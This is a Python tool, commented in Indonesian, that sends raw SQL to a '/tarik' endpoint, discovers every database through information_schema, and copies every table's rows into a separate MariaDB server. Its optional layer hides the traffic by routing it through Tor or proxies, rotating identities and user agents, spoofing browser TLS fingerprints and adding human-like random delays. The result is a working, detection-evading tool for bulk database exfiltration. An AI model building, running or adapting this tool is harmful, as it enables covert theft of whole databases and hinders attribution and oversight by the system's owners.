#!/usr/bin/env python3
"""
DUMPSTER — hit endpoint /tarik & blind dump.

Bisa jalan DENGAN atau TANPA layer security:
  - tanpa  : koneksi langsung, header minimal (default).
  - dengan : pakai modul `security.py` (proxy + UA rotation + jitter) lewat
             flag --secure (atau otomatis bila --proxy/--jitter diberikan).

Mulai dari nol: tidak tahu ada database/tabel/kolom apa pun. Semua ditemukan
lewat query `information_schema` ke endpoint, lalu tiap tabel di-SELECT dan
dirakit jadi INSERT. Karena endpoint sudah meng-convert tipe ke JSON, literal
SQL direkonstruksi memakai DATA_TYPE kolom hasil discovery.

Tujuan tulis: MariaDB destination (DEST_DB_* di .env). Konfigurasi endpoint
via .env: TARIK_ENDPOINT/KUNCI/VERIFY.

Contoh:
    python3 blind_dump_http.py --list                      # tanpa security
    python3 blind_dump_http.py --db seed_random_db          # -> MariaDB tujuan
    python3 blind_dump_http.py --secure --db seed_random_db # pakai layer security
    python3 blind_dump_http.py --proxy socks5h://127.0.0.1:9050 --jitter 0.3,1.5
    python3 blind_dump_http.py --secure --anon-selftest     # intip konfig security
"""

import argparse
import json
import os
import signal
import ssl
import sys
import time
import urllib.request
import urllib.error


# ---------------------------------------------------------------------------
# Logging deskriptif: tiap baris bercap waktu + level + indent. Semua ke stderr
# (stdout dipakai --list). _STAGE menyimpan "posisi sedang apa" untuk konteks
# error bila ada kegagalan.
# ---------------------------------------------------------------------------
_T0 = time.monotonic()
_STAGE = {"desc": "inisialisasi"}


def log(msg, level="*", indent=0):
    el = time.monotonic() - _T0
    sys.stderr.write(f"[{el:6.1f}s][{level}] {'  ' * indent}{msg}\n")
    sys.stderr.flush()


def stage(desc, indent=0):
    """Tandai posisi kerja saat ini (untuk konteks error) lalu umumkan."""
    _STAGE["desc"] = desc
    log(desc + " ...", "*", indent)


def load_dotenv():
    """Loader .env minimal (stdlib). Cari di cwd, dir script, lalu parent-nya."""
    here = os.path.dirname(os.path.abspath(__file__))
    for path in (os.path.join(os.getcwd(), ".env"),
                 os.path.join(here, ".env"),
                 os.path.join(os.path.dirname(here), ".env")):
        if not os.path.isfile(path):
            continue
        with open(path, encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#") or "=" not in line:
                    continue
                k, v = line.split("=", 1)
                os.environ.setdefault(k.strip(), v.strip().strip('"').strip("'"))
        return path
    return None


def load_security_module():
    """Import modul security.py dari folder script (opsional)."""
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import security
    return security


def load_progress_module():
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import progress
    return progress


SYSTEM_SCHEMAS = {
    "information_schema", "performance_schema", "mysql", "sys",
}

# klasifikasi DATA_TYPE (dari information_schema.columns.DATA_TYPE)
NUMERIC_TYPES = {
    "int", "bigint", "smallint", "tinyint", "mediumint",
    "decimal", "float", "double", "year", "bool", "boolean",
}
BINARY_TYPES = {
    "binary", "varbinary", "blob", "tinyblob", "mediumblob",
    "longblob", "bit", "geometry", "point", "linestring", "polygon",
}
DATETIME_TYPES = {"datetime", "timestamp"}


# ---------------------------------------------------------------------------
# Pause: Ctrl-C graceful. Handler set flag; loop dump berhenti di sela batch.
# Ctrl-C kedua -> KeyboardInterrupt (abort). autocommit: baris yang sudah
# commit tetap; resume aman karena offset diturunkan dari COUNT(*) dest.
# ---------------------------------------------------------------------------
_STOP = {"flag": False}


class Paused(Exception):
    pass


def install_pause_handler():
    def handler(signum, frame):
        if _STOP["flag"]:
            raise KeyboardInterrupt
        _STOP["flag"] = True
        sys.stderr.write("\n[pause] menyelesaikan batch berjalan lalu "
                         "berhenti... (Ctrl-C lagi = abort)\n")
    signal.signal(signal.SIGINT, handler)


# ---------------------------------------------------------------------------
# Klien endpoint — transport. Memakai SecurityLayer bila diberikan, kalau None
# jalan polos (opener langsung + header minimal).
# ---------------------------------------------------------------------------
def plain_opener(verify=True):
    if not verify:
        sys.stderr.write("[WARN] verifikasi TLS dimatikan (verify=False) — "
                         "rentan MITM.\n")
    ctx = (ssl.create_default_context() if verify
           else ssl._create_unverified_context())
    return urllib.request.build_opener(
        urllib.request.ProxyHandler({}),
        urllib.request.HTTPSHandler(context=ctx))


class Tarik:
    def __init__(self, endpoint, kunci="direct", verify=True, timeout=60,
                 security=None):
        self.url = endpoint
        self.kunci = kunci
        self.timeout = timeout
        self.security = security
        # Mode secure: SecurityLayer.fetch() mengelola sesinya sendiri (rotasi
        # identitas, cookie jar bersih, OPSEC lint, jitter) — tak ada lagi
        # session manual di sini. verify mode secure dipegang SecurityLayer
        # (TARIK_VERIFY). Mode polos: opener langsung.
        if not security:
            self.opener = plain_opener(verify)

    def query(self, sql):
        """Kirim SQL, kembalikan hasil JSON (list untuk SELECT)."""
        payload = json.dumps({"kunci": self.kunci, "sql": sql}).encode("utf-8")
        headers = {"Content-Type": "application/json"}

        if self.security:
            # fetch() menangani: rotasi identitas (TARIK_ROTATE_EVERY) +
            # stream isolation + OPSEC lint + jitter, lalu mengirim request.
            # Tak ada lagi wait()/headers()/count manual di sini.
            status, text = self.security.fetch(
                "POST", self.url, data=payload, headers=headers,
                timeout=self.timeout)
        else:
            # --- tanpa security: urllib langsung ---
            req = urllib.request.Request(
                self.url, data=payload, headers=headers, method="POST")
            try:
                with self.opener.open(req, timeout=self.timeout) as resp:
                    status, text = (getattr(resp, "status", 200),
                                    resp.read().decode("utf-8"))
            except urllib.error.HTTPError as e:
                status, text = e.code, e.read().decode("utf-8", "replace")

        if status >= 400:
            try:
                detail = json.loads(text).get("detail", text)
            except Exception:
                detail = text
            detail = str(detail)
            if len(detail) > 800:
                detail = detail[:800] + f"… (+{len(detail) - 800} char dipotong)"
            raise RuntimeError(f"endpoint error [HTTP {status}] pada SQL:\n"
                               f"  {sql}\n  -> {detail}")
        return json.loads(text)


# ---------------------------------------------------------------------------
# Util SQL
# ---------------------------------------------------------------------------
def sql_lit(s):
    """Literal string untuk dipakai di dalam WHERE discovery."""
    return "'" + str(s).replace("\\", "\\\\").replace("'", "''") + "'"


def quote_val(s):
    """Quote+escape nilai string jadi literal SQL untuk INSERT."""
    s = (str(s).replace("\\", "\\\\")
               .replace("'", "\\'")
               .replace("\n", "\\n")
               .replace("\r", "\\r")
               .replace("\x00", "\\0")
               .replace("\x1a", "\\Z"))
    return "'" + s + "'"


def fmt_value(val, data_type):
    """Rekonstruksi literal SQL dari nilai JSON + tipe kolom."""
    if val is None:
        return "NULL"

    dt = (data_type or "").lower()

    if dt in BINARY_TYPES:
        s = str(val)
        # endpoint mengirim "0x" + hex; "0x" kosong tak valid
        return s if s not in ("0x", "") else "''"

    if dt in NUMERIC_TYPES:
        if isinstance(val, bool):
            return "1" if val else "0"
        return str(val)

    if dt in DATETIME_TYPES:
        # datetime di-ISO-kan jadi "YYYY-MM-DDTHH:MM:SS" -> ganti T jadi spasi
        return quote_val(str(val).replace("T", " "))

    # date, time, char, varchar, text, enum, set, json, dll -> string
    return quote_val(str(val))


# ---------------------------------------------------------------------------
# Discovery (semua lewat information_schema, fully-qualified)
# ---------------------------------------------------------------------------
def discover_databases(t, include_system=False):
    stage("Discovery database (information_schema.schemata)")
    rows = t.query("SELECT schema_name AS s FROM information_schema.schemata "
                   "ORDER BY schema_name")
    dbs = [r["s"] for r in rows]
    if not include_system:
        dbs = [d for d in dbs if d not in SYSTEM_SCHEMAS]
    log(f"{len(dbs)} database: {', '.join(dbs) or '(kosong)'}", "+")
    return dbs


def discover_tables(t, db):
    stage(f"Discovery tabel di `{db}`", indent=1)
    rows = t.query(
        "SELECT table_name AS n, table_type AS tt "
        "FROM information_schema.tables "
        f"WHERE table_schema = {sql_lit(db)} "
        "ORDER BY FIELD(table_type,'BASE TABLE','VIEW'), table_name")
    res = [(r["n"], r["tt"]) for r in rows]
    nbase = sum(1 for _, tt in res if tt != "VIEW")
    log(f"{len(res)} objek: {nbase} tabel, {len(res) - nbase} view", "+", 1)
    return res


def discover_columns(t, db, table):
    rows = t.query(
        "SELECT column_name AS n, data_type AS d "
        "FROM information_schema.columns "
        f"WHERE table_schema = {sql_lit(db)} AND table_name = {sql_lit(table)} "
        "ORDER BY ordinal_position")
    return [(r["n"], r["d"]) for r in rows]


def discover_pk(t, db, table):
    rows = t.query(
        "SELECT column_name AS n FROM information_schema.statistics "
        f"WHERE table_schema = {sql_lit(db)} AND table_name = {sql_lit(table)} "
        "AND index_name = 'PRIMARY' ORDER BY seq_in_index")
    return [r["n"] for r in rows]


def order_by_clause(pk_cols, n_cols):
    """ORDER BY deterministik: pakai PK bila ada, else semua kolom
    posisional (1..n). Syarat agar OFFSET-resume stabil antar-run."""
    if pk_cols:
        return ", ".join(f"`{c}`" for c in pk_cols)
    return ", ".join(str(i) for i in range(1, n_cols + 1))


def get_create(t, db, table, is_view):
    kind = "VIEW" if is_view else "TABLE"
    rows = t.query(f"SHOW CREATE {kind} `{db}`.`{table}`")
    row = rows[0]
    # kunci hasil SHOW CREATE: "Create Table" / "Create View"
    stmt = None
    for k in ("Create Table", "Create View", "Create View "):
        if k in row:
            stmt = row[k]
            break
    if stmt is None:  # fallback: value string terpanjang
        stmt = max((v for v in row.values() if isinstance(v, str)), key=len)

    # Strip qualifier db sumber agar objek mendarat di db tujuan saat remap
    # (mis. VIEW `seed_random_db`.`latest` -> VIEW `latest`). Seperti mysqldump.
    return stmt.replace(f"`{db}`.", "")


def table_count(t, db, table):
    rows = t.query(f"SELECT COUNT(*) AS c FROM `{db}`.`{table}`")
    return rows[0]["c"]


# ---------------------------------------------------------------------------
# Dump data (paginasi via LIMIT/OFFSET)
# ---------------------------------------------------------------------------
def dump_table_data(t, db, table, columns, sink, batch, progress, src_n=None):
    """Dump data satu tabel via OFFSET. Resume: offset awal = COUNT(*) dest.
    Pause: berhenti di sela batch bila _STOP diset (raise Paused)."""
    col_names = [c[0] for c in columns]
    col_types = {c[0]: c[1] for c in columns}
    col_list = ", ".join(f"`{c}`" for c in col_names)

    pk = discover_pk(t, db, table)
    order = order_by_clause(pk, len(col_names))

    if src_n is None:
        src_n = table_count(t, db, table)    # COUNT(*) eksak (denominator)
    done = sink.count_dest(table)            # resume offset (baris sudah di dest)
    progress.start_table(table, src_n, done)
    if done >= src_n:
        progress.finish_table()
        return

    offset = done
    while offset < src_n:
        if _STOP["flag"]:
            progress.paused()
            raise Paused()
        _STAGE["desc"] = (f"dump `{db}`.`{table}` "
                          f"(batch offset {offset}/{src_n})")
        rows = t.query(
            f"SELECT {col_list} FROM `{db}`.`{table}` "
            f"ORDER BY {order} LIMIT {batch} OFFSET {offset}")
        if not rows:
            break
        values = ["(" + ", ".join(fmt_value(r[c], col_types[c])
                                  for c in col_names) + ")" for r in rows]
        sink.execute(f"INSERT INTO `{table}` ({col_list}) VALUES\n"
                     + ",\n".join(values))
        offset += len(rows)
        progress.update(len(rows))
    progress.finish_table()


# ---------------------------------------------------------------------------
# Sink — tujuan tulis hasil dump
# ---------------------------------------------------------------------------
def idempotent_ddl(ddl, is_view):
    """Ubah DDL hasil SHOW CREATE jadi idempotent (resume-safe, tanpa DROP)."""
    if is_view:
        return ddl.replace("CREATE ", "CREATE OR REPLACE ", 1)
    return ddl.replace("CREATE TABLE ", "CREATE TABLE IF NOT EXISTS ", 1)


class MariaDBSink:
    """Tulis dump LANGSUNG ke MariaDB tujuan, resume-safe."""
    def __init__(self, conf):
        import pymysql
        self.label = f"{conf['user']}@{conf['host']}:{conf['port']}"
        self.conn = pymysql.connect(autocommit=True, **conf)
        self.cur = self.conn.cursor()
        self.cur.execute("SET FOREIGN_KEY_CHECKS=0")

    def execute(self, sql):
        self.cur.execute(sql)

    def ensure_database(self, db, fresh=False):
        if fresh:
            self.cur.execute(f"DROP DATABASE IF EXISTS `{db}`")
        self.cur.execute(f"CREATE DATABASE IF NOT EXISTS `{db}` "
                         f"DEFAULT CHARACTER SET utf8mb4")
        self.cur.execute(f"USE `{db}`")

    def count_dest(self, table):
        self.cur.execute(f"SELECT COUNT(*) FROM `{table}`")
        return int(self.cur.fetchone()[0])

    def finish(self):
        self.cur.close()
        self.conn.close()
        sys.stderr.write(f"\nSelesai -> MariaDB {self.label}\n")


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------
def main():
    load_dotenv()

    ap = argparse.ArgumentParser(
        description="Dumpster: hit endpoint /tarik & blind dump "
                    "(dengan/tanpa layer security)")
    # --- source (endpoint) ---
    ap.add_argument("--endpoint", default=os.environ.get("TARIK_ENDPOINT"),
                    help="URL lengkap endpoint /tarik (default dari TARIK_ENDPOINT)")
    ap.add_argument("--url", default=None,
                    help="base URL (alternatif --endpoint; ditambah '/tarik')")
    ap.add_argument("--kunci", default=os.environ.get("TARIK_KUNCI", "direct"))
    ap.add_argument("--verify", action="store_true",
                    default=str(os.environ.get("TARIK_VERIFY", "")).lower()
                    in ("1", "true", "yes", "on"),
                    help="verifikasi TLS (default dari TARIK_VERIFY)")
    ap.add_argument("--db", default=None, help="batasi ke satu database sumber")
    ap.add_argument("--include-system", action="store_true")
    ap.add_argument("--list", action="store_true", help="list saja, tanpa dump")
    ap.add_argument("--no-create", action="store_true")
    ap.add_argument("--batch", type=int, default=10000)
    # --- destination ---
    ap.add_argument("--dest-db", default=os.environ.get("DEST_DB_NAME"),
                    help="nama database tujuan (override; default dari DEST_DB_NAME)")
    ap.add_argument("--fresh", action="store_true",
                    help="DROP DATABASE tujuan dulu (mulai dari 0, bukan resume)")
    # --- layer security (opsional) ---
    sec = ap.add_argument_group("layer security (opsional)")
    sec.add_argument("--secure", action="store_true",
                     help="aktifkan layer security (modul security.py)")
    sec.add_argument("--no-secure", action="store_true",
                     help="paksa NONAKTIF walau --proxy/--jitter diberikan")
    sec.add_argument("--proxy", default=None,
                     help="socks5h://host:port | socks5:// | socks4a:// | http://"
                          " (implikasi: mengaktifkan --secure)")
    sec.add_argument("--tor", action="store_true",
                     help="rutekan lewat Tor (socks5h://127.0.0.1:9050); "
                          "implikasi: --secure")
    sec.add_argument("--tor-port", type=int, default=None,
                     help="port SOCKS Tor (default 9050)")
    sec.add_argument("--impersonate", default=None,
                     help="TLS-impersonation via curl_cffi (mis. chrome131, "
                          "edge127, safari17_0); implikasi: --secure")
    sec.add_argument("--jitter", default=None,
                     help="jeda acak antar request 'min,max' detik (mis. 0.3,1.5)")
    sec.add_argument("--no-rotate-ua", action="store_true",
                     help="matikan rotasi User-Agent")
    sec.add_argument("--seed", type=int, default=None,
                     help="seed RNG (UA/jitter reproducible untuk validasi)")
    sec.add_argument("--debug", action="store_true",
                     help="cetak UA & sleep tiap request ke stderr")
    sec.add_argument("--anon-selftest", action="store_true",
                     help="tampilkan konfigurasi security lalu keluar")
    sec.add_argument("--anon-selftest-live", action="store_true",
                     help="self-test NYATA: tembak endpoint, cek IP exit & JA3")
    sec.add_argument("--rotate-every", type=int,
                     default=int(os.environ.get("TARIK_ROTATE_EVERY", "0") or 0),
                     help="ganti identitas (exit+cookie+UA) tiap N request "
                          "(0=off; default dari TARIK_ROTATE_EVERY)")
    sec.add_argument("--rotate-mode", choices=("isolate", "newnym"),
                     default=os.environ.get("TARIK_ROTATE_MODE", "isolate"),
                     help="cara rotasi: isolate (halus) | newnym (semua circuit)")
    sec.add_argument("--opsec-strict", action="store_true",
                     default=str(os.environ.get("TARIK_OPSEC_STRICT", "")).lower()
                     in ("1", "true", "yes", "on"),
                     help="TOLAK request yang membawa identifier "
                          "(auth/cookie/email/token panjang)")
    sec.add_argument("--jitter-dist", choices=("uniform", "exp"),
                     default=os.environ.get("TARIK_JITTER_DIST", "uniform"),
                     help="distribusi jitter (exp lebih menyerupai manusia)")
    args = ap.parse_args()

    # resolusi endpoint
    endpoint = args.endpoint
    if not endpoint and args.url:
        endpoint = args.url.rstrip("/") + "/tarik"
    if not endpoint:
        endpoint = "https://localhost:8000/tarik"

    # --- tentukan apakah layer security dipakai ---
    use_secure = (args.secure or bool(args.proxy) or bool(args.jitter)
                  or args.no_rotate_ua or args.anon_selftest
                  or args.anon_selftest_live or args.tor
                  or bool(args.impersonate) or args.rotate_every > 0
                  or args.opsec_strict)
    if args.no_secure:
        use_secure = False

    security = None
    if use_secure:
        seclayer = load_security_module()
        tor_proxy = (f"socks5h://127.0.0.1:{args.tor_port}"
                     if args.tor_port else None)
        # JANGAN paksa verify=False (default consumer) ke SecurityLayer — itu
        # mematikan verifikasi sertifikat & membuka MITM exit-node. Kirim True
        # hanya bila operator eksplisit --verify / TARIK_VERIFY; selain itu
        # biarkan default SecurityLayer (verify=True).
        verify_override = True if args.verify else None
        security = seclayer.from_env(
            proxy=args.proxy, tor=args.tor, tor_proxy=tor_proxy,
            impersonate=args.impersonate, jitter=args.jitter,
            rotate_ua=not args.no_rotate_ua, seed=args.seed, debug=args.debug,
            verify=verify_override, rotate_every=args.rotate_every,
            rotate_mode=args.rotate_mode, opsec_strict=args.opsec_strict,
            jitter_dist=args.jitter_dist)

    if args.anon_selftest:
        print(security.selftest_text(endpoint))
        return
    if args.anon_selftest_live:
        print(security.selftest_live())
        return

    t = Tarik(endpoint, kunci=args.kunci, verify=args.verify, security=security)

    if security:
        bits = ["Tor" if getattr(security, "is_tor", False)
                else (security.proxy_url or "proxy")]
        if security.impersonate:
            bits.append(f"impersonate={security.impersonate}")
        if getattr(security, "rotate_every", 0):
            bits.append(f"rotate/{security.rotate_every}")
        sec_desc = "AKTIF (" + ", ".join(bits) + ")"
    else:
        sec_desc = "tidak (koneksi langsung)"
    log(f"Source  : {endpoint}")
    log(f"Security: {sec_desc}")

    sink = None
    try:
        if args.db:
            dbs = [args.db]
            log(f"Database dibatasi ke: `{args.db}`")
        else:
            dbs = discover_databases(t, args.include_system)

        if args.list:
            stage("Listing tabel + hitung baris (tanpa dump)")
            for db in dbs:
                print(f"[{db}]")
                for name, ttype in discover_tables(t, db):
                    cnt = (table_count(t, db, name)
                           if ttype == "BASE TABLE" else "-")
                    print(f"   {name:<40} {ttype:<12} rows={cnt}")
            log("Listing selesai", "+")
            return

        progmod = load_progress_module()
        install_pause_handler()

        dest_conf = dict(
            host=os.environ.get("DEST_DB_HOST", "127.0.0.1"),
            port=int(os.environ.get("DEST_DB_PORT", "3306")),
            user=os.environ.get("DEST_DB_USER", "admin"),
            password=os.environ.get("DEST_DB_PASS", "admin"),
            charset="utf8mb4",
        )
        stage(f"Koneksi MariaDB tujuan "
              f"{dest_conf['user']}@{dest_conf['host']}:{dest_conf['port']}")
        sink = MariaDBSink(dest_conf)
        log(f"terhubung: {sink.label}", "+")

        if args.dest_db and len(dbs) > 1:
            log("--dest-db dengan banyak sumber; tabel digabung ke satu "
                "tujuan (rawan tabrakan nama)", "!")

        ensured = set()
        for db in dbs:
            target = args.dest_db or db
            sink.ensure_database(
                target, fresh=args.fresh and target not in ensured)
            ensured.add(target)
            log(f"=== DB `{db}` -> `{target}` ===")

            tables = discover_tables(t, db)
            base = [name for name, ttype in tables if ttype != "VIEW"]

            # pass 1: pastikan schema ada (idempotent) supaya count_dest aman
            if not args.no_create:
                stage(f"Buat schema {len(tables)} objek di `{target}` "
                      f"(idempotent)", indent=1)
                for name, ttype in tables:
                    is_view = (ttype == "VIEW")
                    _STAGE["desc"] = (f"buat schema {'view' if is_view else 'tabel'}"
                                      f" `{name}`")
                    sink.execute(idempotent_ddl(
                        get_create(t, db, name, is_view), is_view))
                log("schema siap", "+", 1)

            stage(f"Hitung baris {len(base)} tabel (sumber & tujuan)", indent=1)
            src_counts = {n: table_count(t, db, n) for n in base}
            grand = sum(src_counts.values())
            done0 = sum(sink.count_dest(n) for n in base)
            log(f"sumber={grand} baris, sudah di tujuan={done0}, "
                f"sisa={grand - done0}", "+", 1)
            progress = progmod.Progress(grand, done_already=done0)

            # pass 2: dump data
            for i, name in enumerate(base, 1):
                stage(f"Dump `{db}`.`{name}` ({i}/{len(base)}) "
                      f"~{src_counts[name]} baris", indent=1)
                columns = discover_columns(t, db, name)
                dump_table_data(t, db, name, columns, sink, args.batch,
                                progress, src_counts[name])
            progress.close()

        sink.finish()
        log("SELESAI", "+")

    except Paused:
        if sink:
            sink.finish()
        log("berhenti; jalankan perintah yang sama untuk lanjut.", "!")
        sys.exit(130)
    except RuntimeError as e:
        # error app-level dari endpoint (HTTP>=400): pesannya sudah memuat
        # SQL + detail dari server.
        log(f"GAGAL saat: {_STAGE['desc']}", "ERR")
        sys.stderr.write(str(e) + "\n")
        if sink:
            try:
                sink.finish()
            except Exception:
                pass
        sys.exit(1)
    except Exception as e:  # noqa: BLE001 — transport/jaringan/lainnya
        log(f"GAGAL saat: {_STAGE['desc']}", "ERR")
        log(f"{type(e).__name__}: {e}", "ERR")
        msg = str(e).lower()
        if "refused" in msg or "10061" in msg or "connect" in msg:
            log("petunjuk: proxy/Tor tampaknya tidak jalan. Cek: "
                "'ss -tlnp | grep 9050' & 'systemctl status tor'.", "!")
        elif "certificate" in msg or "ssl" in msg:
            log("petunjuk: masalah verifikasi TLS. Jika endpoint internal "
                "ber-cert self-signed, set TARIK_VERIFY=false (sadar risiko).", "!")
        if sink:
            try:
                sink.finish()
            except Exception:
                pass
        sys.exit(1)


if __name__ == "__main__":
    main()